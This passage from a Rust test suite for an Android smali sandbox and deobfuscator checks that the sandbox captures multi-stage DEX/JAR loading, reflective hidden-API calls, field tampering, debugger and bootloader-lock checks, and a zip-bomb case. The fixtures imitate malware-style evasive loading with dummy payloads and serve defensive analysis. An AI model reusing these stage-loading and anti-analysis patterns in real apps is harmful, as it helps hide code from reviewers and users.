            "expected VFS budget refusal, got {:?}",
            rep_boom.response.refusal
        );
    })
    .expect("smali test ran");
}

const W13A_DEX_CAPTURE_SMALI: &str = r#".class public Ltest/W13DexCapture;
.super Ljava/lang/Object;

.method public static loadStage2([B[B[B)Ljava/lang/String;
    .registers 9
    # 1. InMemoryDexClassLoader(ByteBuffer.wrap(dex1), parent)
    invoke-static {p0}, Ljava/nio/ByteBuffer;->wrap([B)Ljava/nio/ByteBuffer;
    move-result-object v0
    const-class v1, Ltest/W13DexCapture;
    invoke-virtual {v1}, Ljava/lang/Class;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v1
    new-instance v2, Ldalvik/system/InMemoryDexClassLoader;
    invoke-direct {v2, v0, v1}, Ldalvik/system/InMemoryDexClassLoader;-><init>(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V

    # 2. Write dex2 to VFS and load via DexClassLoader
    const-string v0, "/data/data/com.example.app/files/stage2.dex"
    new-instance v3, Ljava/io/FileOutputStream;
    invoke-direct {v3, v0}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v3, p1}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V

    new-instance v3, Ldalvik/system/DexClassLoader;
    const-string v4, "/data/data/com.example.app/cache"
    const/4 v5, 0x0
    invoke-direct {v3, v0, v4, v5, v1}, Ldalvik/system/DexClassLoader;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/ClassLoader;)V

    # 3. Write jar3 to VFS and load via PathClassLoader
    const-string v0, "/data/data/com.example.app/files/stage2.jar"
    new-instance v4, Ljava/io/FileOutputStream;
    invoke-direct {v4, v0}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v4, p2}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v4}, Ljava/io/FileOutputStream;->close()V

    new-instance v4, Ldalvik/system/PathClassLoader;
    invoke-direct {v4, v0, v1}, Ldalvik/system/PathClassLoader;-><init>(Ljava/lang/String;Ljava/lang/ClassLoader;)V

    # Loading a known program class succeeds via ClassLoader.loadClass
    const-string v0, "test.W13DexCapture"
    invoke-virtual {v2, v0}, Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static loadMissingStage2Class([B)Ljava/lang/Class;
    .registers 4
    invoke-static {p0}, Ljava/nio/ByteBuffer;->wrap([B)Ljava/nio/ByteBuffer;
    move-result-object v0
    const/4 v1, 0x0
    new-instance v2, Ldalvik/system/InMemoryDexClassLoader;
    invoke-direct {v2, v0, v1}, Ldalvik/system/InMemoryDexClassLoader;-><init>(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V
    const-string v0, "com.stage2.HiddenPayload"
    invoke-virtual {v2, v0}, Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w13a_dynamic_dex_classloader_and_in_memory_dex_capture() {
    with_smali(&[("W13DexCapture.smali", W13A_DEX_CAPTURE_SMALI)], |p| {
        let lift = lift_fn(p);
        let dex1 = b"dex\n035\0in-memory-stage2-payload".to_vec();
        let dex2 = b"dex\n038\0file-backed-stage2-payload".to_vec();
        let jar3 = b"PK\x03\x04stage2-jar-payload".to_vec();
        let to_wire =
            |b: &[u8]| WireValue::Array(WireArray::Byte(b.iter().map(|&x| x as i8).collect()));

        let m_load = find_method(
            p,
            "Ltest/W13DexCapture;",
            "loadStage2",
            "([B[B[B)Ljava/lang/String;",
        );
        let rep = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(
                m_load,
                vec![to_wire(&dex1), to_wire(&dex2), to_wire(&jar3)],
            )),
        );
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "test.W13DexCapture"
        );

        // Both DEX payloads and the JAR payload must appear in SandboxReport::artifacts with exact bytes.
        assert!(
            rep.artifacts.iter().any(|a| {
                a.kind == EvalArtifactKind::DynamicDex
                    && &*a.path == "in-memory-dex-0.dex"
                    && a.bytes == dex1
            }),
            "missing in-memory DynamicDex artifact: {:?}",
            rep.artifacts
        );
        assert!(
            rep.artifacts.iter().any(|a| {
                a.kind == EvalArtifactKind::DynamicDex
                    && &*a.path == "/data/user/0/com.example.app/files/stage2.dex"
                    && a.bytes == dex2
            }),
            "missing file-backed DynamicDex artifact: {:?}",
            rep.artifacts
        );
        assert!(
            rep.artifacts.iter().any(|a| {
                a.kind == EvalArtifactKind::DynamicJar
                    && &*a.path == "/data/user/0/com.example.app/files/stage2.jar"
                    && a.bytes == jar3
            }),
            "missing DynamicJar artifact: {:?}",
            rep.artifacts
        );

        // Loading an unparsed stage-2 class refuses cleanly with MissingEnv AND still exports the artifact!
        let m_missing = find_method(
            p,
            "Ltest/W13DexCapture;",
            "loadMissingStage2Class",
            "([B)Ljava/lang/Class;",
        );
        let rep_miss = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_missing, vec![to_wire(&dex1)])),
        );
        assert_eq!(
            rep_miss.response.status,
            EvalStatus::Refused,
            "{rep_miss:?}"
        );
        assert!(
            rep_miss
                .missing_env
                .iter()
                .any(|m| m.reason.contains("captured in artifacts")),
            "expected MissingEnv noting stage-2 capture, got {:?}",
            rep_miss.missing_env
        );
        assert!(
            rep_miss
                .artifacts
                .iter()
                .any(|a| a.kind == EvalArtifactKind::DynamicDex && a.bytes == dex1),
            "captured stage-2 DEX must still be returned even when loadClass refuses"
        );
    })
    .expect("smali test ran");
}

const W13A_RUNNABLE_SMALI: &str = r".class public Ltest/W13Task;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.field private delta:I

.method public constructor <init>(I)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput p1, p0, Ltest/W13Task;->delta:I
    return-void
.end method

.method public run()V
    .registers 3
    sget v0, Ltest/W13ReflectEnv;->acc:I
    iget v1, p0, Ltest/W13Task;->delta:I
    add-int/2addr v0, v1
    sput v0, Ltest/W13ReflectEnv;->acc:I
    return-void
.end method
";

const W13A_SUBTHREAD_SMALI: &str = r".class public Ltest/W13SubThread;
.super Ljava/lang/Thread;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Thread;-><init>()V
    return-void
.end method

.method public run()V
    .registers 2
    sget v0, Ltest/W13ReflectEnv;->acc:I
    add-int/lit8 v0, v0, 0x64
    sput v0, Ltest/W13ReflectEnv;->acc:I
    return-void
.end method
";

const W13A_REFLECT_ENV_SMALI: &str = r#".class public Ltest/W13ReflectEnv;
.super Ljava/lang/Object;

.field public static acc:I
.field private static secretStatic:I
.field private instVal:I

.method public constructor <init>()V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    const/4 v0, 0x1
    iput v0, p0, Ltest/W13ReflectEnv;->instVal:I
    return-void
.end method

.method public static exerciseAll([B)Ljava/lang/String;
    .registers 11
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "|"

    # 1. Reflective framework invoke: Base64.decode("aGVsbG8=", 0)
    const-string v2, "android.util.Base64"
    invoke-static {v2}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    const/4 v3, 0x2
    new-array v4, v3, [Ljava/lang/Class;
    const/4 v5, 0x0
    const-class v6, Ljava/lang/String;
    aput-object v6, v4, v5
    const/4 v6, 0x1
    sget-object v7, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    aput-object v7, v4, v6
    const-string v7, "decode"
    invoke-virtual {v2, v7, v4}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v2

    new-array v4, v3, [Ljava/lang/Object;
    const-string v7, "aGVsbG8="
    aput-object v7, v4, v5
    invoke-static {v5}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v7
    aput-object v7, v4, v6
    const/4 v7, 0x0
    invoke-virtual {v2, v7, v4}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v2
    check-cast v2, [B
    new-instance v4, Ljava/lang/String;
    invoke-direct {v4, v2}, Ljava/lang/String;-><init>([B)V
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 2. Reflective framework ctor: Class.forName("dalvik.system.InMemoryDexClassLoader").getConstructor(...).newInstance(...)
    const-string v2, "dalvik.system.InMemoryDexClassLoader"
    invoke-static {v2}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    new-array v4, v3, [Ljava/lang/Class;
    const-class v8, Ljava/nio/ByteBuffer;
    aput-object v8, v4, v5
    const-class v8, Ljava/lang/ClassLoader;
    aput-object v8, v4, v6
    invoke-virtual {v2, v4}, Ljava/lang/Class;->getConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v2
    new-array v4, v3, [Ljava/lang/Object;
    invoke-static {p0}, Ljava/nio/ByteBuffer;->wrap([B)Ljava/nio/ByteBuffer;
    move-result-object v8
    aput-object v8, v4, v5
    aput-object v7, v4, v6
    invoke-virtual {v2, v4}, Ljava/lang/reflect/Constructor;->newInstance([Ljava/lang/Object;)Ljava/lang/Object;

    # 3. Reflective hidden framework invoke: SystemProperties.get("ro.allow.mock.location")
    const-string v2, "android.os.SystemProperties"
    invoke-static {v2}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    new-array v4, v6, [Ljava/lang/Class;
    const-class v8, Ljava/lang/String;
    aput-object v8, v4, v5
    const-string v8, "get"
    invoke-virtual {v2, v8, v4}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v2
    new-array v4, v6, [Ljava/lang/Object;
    const-string v8, "ro.allow.mock.location"
    aput-object v8, v4, v5
    invoke-virtual {v2, v7, v4}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v2
    check-cast v2, Ljava/lang/String;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 4. Field.set on private static field and Field.setInt on private instance field
    const-class v2, Ltest/W13ReflectEnv;
    const-string v4, "secretStatic"
    invoke-virtual {v2, v4}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v4
    invoke-virtual {v4, v6}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    const/16 v8, 0x4d
    invoke-static {v8}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v8
    invoke-virtual {v4, v7, v8}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V

    new-instance v4, Ltest/W13ReflectEnv;
    invoke-direct {v4}, Ltest/W13ReflectEnv;-><init>()V
    const-string v8, "instVal"
    invoke-virtual {v2, v8}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v2
    invoke-virtual {v2, v6}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    const/16 v8, 0x2a
    invoke-virtual {v2, v4, v8}, Ljava/lang/reflect/Field;->setInt(Ljava/lang/Object;I)V

    sget v2, Ltest/W13ReflectEnv;->secretStatic:I
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget v2, v4, Ltest/W13ReflectEnv;->instVal:I
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 5. Debug, Process, SystemProperties direct calls
    invoke-static {}, Landroid/os/Debug;->isDebuggerConnected()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-static {}, Landroid/os/Process;->myPid()I
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v2, "ro.product.model"
    invoke-static {v2}, Landroid/os/SystemProperties;->get(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v2, "ro.boot.flash.locked"
    invoke-static {v2, v5}, Landroid/os/SystemProperties;->getBoolean(Ljava/lang/String;Z)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 6. Deterministic virtual clock (monotonic +1 ms / +1_000_000 ns)
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v4
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v8
    sub-long/2addr v8, v4
    invoke-virtual {v0, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    const-string v2, "+"
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v8, v9}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 7. Inline Thread.start (Runnable + subclass) & Handler.post / postDelayed
    new-instance v2, Ltest/W13Task;
    const/4 v4, 0x5
    invoke-direct {v2, v4}, Ltest/W13Task;-><init>(I)V
    new-instance v4, Ljava/lang/Thread;
    invoke-direct {v4, v2}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v4}, Ljava/lang/Thread;->start()V
    invoke-virtual {v4}, Ljava/lang/Thread;->join()V

    new-instance v2, Ltest/W13SubThread;
    invoke-direct {v2}, Ltest/W13SubThread;-><init>()V
    invoke-virtual {v2}, Ltest/W13SubThread;->start()V

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;
    move-result-object v2
    new-instance v4, Landroid/os/Handler;
    invoke-direct {v4, v2}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V
    new-instance v2, Ltest/W13Task;
    const/4 v5, 0x7
    invoke-direct {v2, v5}, Ltest/W13Task;-><init>(I)V
    invoke-virtual {v4, v2}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z
    new-instance v2, Ltest/W13Task;
    const/16 v5, 0xb
    invoke-direct {v2, v5}, Ltest/W13Task;-><init>(I)V
    const-wide/16 v8, 0x32
    invoke-virtual {v4, v2, v8, v9}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    sget v2, Ltest/W13ReflectEnv;->acc:I
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static readClock()J
    .registers 2
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v0
    return-wide v0
.end method
"#;

#[test]
fn w13a_reflective_framework_invoke_field_set_and_malware_env() {
    with_smali(
        &[
            ("W13Task.smali", W13A_RUNNABLE_SMALI),
            ("W13SubThread.smali", W13A_SUBTHREAD_SMALI),
            ("W13ReflectEnv.smali", W13A_REFLECT_ENV_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let dex_bytes = b"dex\n035\0reflect-ctor-dex".to_vec();
            let dex_wire = WireValue::Array(WireArray::Byte(
                dex_bytes.iter().map(|&b| b as i8).collect(),
            ));

            let m_all = find_method(
                p,
                "Ltest/W13ReflectEnv;",
                "exerciseAll",
                "([B)Ljava/lang/String;",
            );
            let rep = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_all, vec![dex_wire]))
                    .with_device(DeviceProfile::S24Ultra),
            );
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            // acc = 5 (Thread(Runnable)) + 100 (SubThread) + 7 (Handler.post) + 11 (Handler.postDelayed) = 123
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                "hello|0|77|42|false|10420|SM-S928B|true|1735689600000+1|123"
            );

            // Reflective InMemoryDexClassLoader constructor must have captured the DEX artifact!
            assert!(
                rep.artifacts.iter().any(|a| {
                    a.kind == EvalArtifactKind::DynamicDex
                        && &*a.path == "in-memory-dex-0.dex"
                        && a.bytes == dex_bytes
                }),
                "expected reflectively constructed InMemoryDexClassLoader artifact, got {:?}",
                rep.artifacts
            );

            // Mutated statics include Field.set on secretStatic=77 and inline Thread/Handler acc=123.
            let statics: HashMap<&str, &WireValue> = rep
                .response
                .mutated_statics
                .iter()
                .map(|s| (&*s.field, &s.value))
                .collect();
            assert_eq!(
                statics.get("Ltest/W13ReflectEnv;->secretStatic:I"),
                Some(&&WireValue::Int(77))
            );
            assert_eq!(
                statics.get("Ltest/W13ReflectEnv;->acc:I"),
                Some(&&WireValue::Int(123))
            );

            // User --mock ALWAYS takes precedence over deterministic virtual clock!
            let m_clk = find_method(p, "Ltest/W13ReflectEnv;", "readClock", "()J");
            let mut req_mock = base_req(m_clk, vec![]);
            req_mock.mocks.push(EvalMock {
                member: MemberRef::new("Ljava/lang/System;", "currentTimeMillis", "()J"),
                return_value: WireValue::Long(999_888_777),
            });
            let rep_mock = eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req_mock));
            assert_eq!(
                rep_mock.response.status,
                EvalStatus::Returned,
                "{rep_mock:?}"
            );
            assert_eq!(rep_mock.response.value, Some(WireValue::Long(999_888_777)));
        },
    )
    .expect("smali test ran");
}

const W13A_PUREFOLD_ISO_SMALI: &str = r#".class public Ltest/W13PureIso;
.super Ljava/lang/Object;

.field public static x:I

.method public static tryFos()V
    .registers 2
    new-instance v0, Ljava/io/FileOutputStream;
    const-string v1, "/tmp/no.bin"
    invoke-direct {v0, v1}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    return-void
.end method

.method public static tryBaos()I
    .registers 2
    new-instance v0, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V
    invoke-virtual {v0}, Ljava/io/ByteArrayOutputStream;->size()I
    move-result v0
    return v0
.end method

.method public static tryInMemoryDex([B)Ljava/lang/Object;
    .registers 4
    invoke-static {p0}, Ljava/nio/ByteBuffer;->wrap([B)Ljava/nio/ByteBuffer;
    move-result-object v0
    const/4 v1, 0x0
    new-instance v2, Ldalvik/system/InMemoryDexClassLoader;
    invoke-direct {v2, v0, v1}, Ldalvik/system/InMemoryDexClassLoader;-><init>(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V
    return-object v2
.end method

.method public static tryFieldSet()V
    .registers 4
    const-class v0, Ltest/W13PureIso;
    const-string v1, "x"
    invoke-virtual {v0, v1}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v1, 0x0
    const/4 v2, 0x7
    invoke-static {v2}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v2
    invoke-virtual {v0, v1, v2}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V
    return-void
.end method

.method public static tryDebug()Z
    .registers 1
    invoke-static {}, Landroid/os/Debug;->isDebuggerConnected()Z
    move-result v0
    return v0
.end method

.method public static tryClock()J
    .registers 2
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v0
    return-wide v0
.end method

.method public static tryClassLoader()Ljava/lang/ClassLoader;
    .registers 1
    const-class v0, Ltest/W13PureIso;
    invoke-virtual {v0}, Ljava/lang/Class;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w13a_pure_fold_isolation_for_vfs_dex_reflection_and_clock() {
    with_smali(&[("W13PureIso.smali", W13A_PUREFOLD_ISO_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();
        let mut ev = Evaluator::new(EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        });

        // Pure JLS `ByteArrayOutputStream` (Stage 1) is deterministic and folds cleanly under PureFold.
        {
            let mid = find_method(p, "Ltest/W13PureIso;", "tryBaos", "()I");
            let out = ev.call(
                &RootCall {
                    site: mid,
                    kind: InvokeKind::Static,
                    method: mid,
                    args: vec![],
                },
                &mut Fuel::new(200_000),
            );
            assert!(
                matches!(out.result, Ok(Returned::Value { value: WireValue::Int(0), .. })),
                "Pure-JLS ByteArrayOutputStream should fold cleanly under PureFold, got {:?}",
                out.result
            );
        }

        let cases: &[(&str, &str, Vec<CallArg>)] = &[
            ("tryFos", "()V", vec![]),
            (
                "tryInMemoryDex",
                "([B)Ljava/lang/Object;",
                vec![CallArg::new(WireValue::Array(WireArray::Byte(vec![1, 2])))],
            ),
            ("tryFieldSet", "()V", vec![]),
            ("tryDebug", "()Z", vec![]),
            ("tryClock", "()J", vec![]),
            ("tryClassLoader", "()Ljava/lang/ClassLoader;", vec![]),
        ];

        for (name, desc, args) in cases {
            let mid = find_method(p, "Ltest/W13PureIso;", name, desc);
            let out = ev.call(
                &RootCall {
                    site: mid,
                    kind: InvokeKind::Static,
                    method: mid,
                    args: args.clone(),
                },
                &mut Fuel::new(200_000),
            );
            assert!(
                out.result.is_err(),
                "Wave 13 sandbox feature `{name}{desc}` MUST refuse under EvalMode::PureFold, got {:?}",
                out.result
            );
        }
    })
    .expect("smali test ran");
}

// =========================================================================
// Wave 13 Blind-Audit Regression Tests
// =========================================================================

const W13_AUDIT_CLINIT_TARGET_SMALI: &str = r".class public Ltest/W13ClinitTarget;
.super Ljava/lang/Object;

.field public static ran:I

.method static constructor <clinit>()V
    .registers 1
    const/16 v0, 0x2a
    sput v0, Ltest/W13ClinitTarget;->ran:I
    return-void
.end method
";

const W13_AUDIT_SUBCLASS_SMALI: &str = r".class public Ltest/W13OverrideThread;
.super Ljava/lang/Thread;

.field public static hit:I

.method public constructor <init>(Ljava/lang/Runnable;)V
    .registers 2
    invoke-direct {p0, p1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    return-void
.end method

.method public run()V
    .registers 2
    sget v0, Ltest/W13OverrideThread;->hit:I
    add-int/lit8 v0, v0, 0xa
    sput v0, Ltest/W13OverrideThread;->hit:I
    return-void
.end method
";

const W13_AUDIT_SMALI: &str = r#".class public Ltest/W13Audit;
.super Ljava/lang/Object;

.field public final finalInst:I
.field public static final finalStatic:I = 0x7

.method public constructor <init>()V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    const/4 v0, 0x5
    iput v0, p0, Ltest/W13Audit;->finalInst:I
    return-void
.end method

.method public static tryZipBombCaught([B)Ljava/lang/String;
    .registers 5
    const-string v0, "/tmp/bomb.zip"
    new-instance v1, Ljava/io/FileOutputStream;
    invoke-direct {v1, v0}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v1, p0}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v1}, Ljava/io/FileOutputStream;->close()V

    new-instance v1, Ljava/util/zip/ZipFile;
    invoke-direct {v1, v0}, Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V
    const-string v2, "bomb.bin"
    invoke-virtual {v1, v2}, Ljava/util/zip/ZipFile;->getEntry(Ljava/lang/String;)Ljava/util/zip/ZipEntry;
    move-result-object v2
    :try_start
    invoke-virtual {v1, v2}, Ljava/util/zip/ZipFile;->getInputStream(Ljava/util/zip/ZipEntry;)Ljava/io/InputStream;
    move-result-object v3
    :try_end
    .catch Ljava/lang/Throwable; {:try_start .. :try_end} :catch_all
    const-string v0, "ok"
    return-object v0
    :catch_all
    const-string v0, "caught-should-not-happen"
    return-object v0
.end method

.method public static checkFileAbsAndAlias(Landroid/content/Context;)Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "|"

    # File("stage2.dex").getAbsolutePath() must match FileOutputStream("stage2.dex") and /data/user/0/<pkg>/files
    new-instance v2, Ljava/io/File;
    const-string v3, "stage2.dex"
    invoke-direct {v2, v3}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # Write via Context.getFilesDir()/alias.txt and read via /data/data/<pkg>/files/alias.txt
    invoke-virtual {p0}, Landroid/content/Context;->getFilesDir()Ljava/io/File;
    move-result-object v2
    new-instance v3, Ljava/io/File;
    const-string v4, "alias.txt"
    invoke-direct {v3, v2, v4}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    new-instance v4, Ljava/io/FileOutputStream;
    invoke-direct {v4, v3}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
    const-string v5, "aliased-ok"
    invoke-virtual {v5}, Ljava/lang/String;->getBytes()[B
    move-result-object v5
    invoke-virtual {v4, v5}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v4}, Ljava/io/FileOutputStream;->close()V

    new-instance v3, Ljava/io/FileInputStream;
    const-string v4, "/data/data/com.acme.audit/files/alias.txt"
    invoke-direct {v3, v4}, Ljava/io/FileInputStream;-><init>(Ljava/lang/String;)V
    const/16 v4, 0x20
    new-array v4, v4, [B
    invoke-virtual {v3, v4}, Ljava/io/FileInputStream;->read([B)I
    move-result v5
    new-instance v2, Ljava/lang/String;
    const/4 v6, 0x0
    invoke-direct {v2, v4, v6, v5}, Ljava/lang/String;-><init>([BII)V
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static setPublicFinalUncaught()V
    .registers 4
    new-instance v0, Ltest/W13Audit;
    invoke-direct {v0}, Ltest/W13Audit;-><init>()V
    const-class v1, Ltest/W13Audit;
    const-string v2, "finalInst"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v1
    const/16 v2, 0x63
    invoke-static {v2}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v2
    invoke-virtual {v1, v0, v2}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V
    return-void
.end method

.method public static setPublicFinalCaught()Ljava/lang/String;
    .registers 4
    new-instance v0, Ltest/W13Audit;
    invoke-direct {v0}, Ltest/W13Audit;-><init>()V
    const-class v1, Ltest/W13Audit;
    const-string v2, "finalInst"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v1
    const/16 v2, 0x63
    :try_start
    invoke-virtual {v1, v0, v2}, Ljava/lang/reflect/Field;->setInt(Ljava/lang/Object;I)V
    :try_end
    .catch Ljava/lang/IllegalAccessException; {:try_start .. :try_end} :catch_iae
    const-string v0, "not-thrown"
    return-object v0
    :catch_iae
    const-string v0, "caught-iae"
    return-object v0
.end method

.method public static setNullWrongType()V
    .registers 4
    const-class v0, Ltest/W13Audit;
    const-string v1, "finalInst"
    invoke-virtual {v0, v1}, Ljava/lang/Class;->getField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v1, 0x1
    invoke-virtual {v0, v1}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    const/4 v1, 0x0
    const-string v2, "wrong-type"
    invoke-virtual {v0, v1, v2}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V
    return-void
.end method

.method public static forName3Clinit(Z)I
    .registers 4
    const-class v0, Ltest/W13Audit;
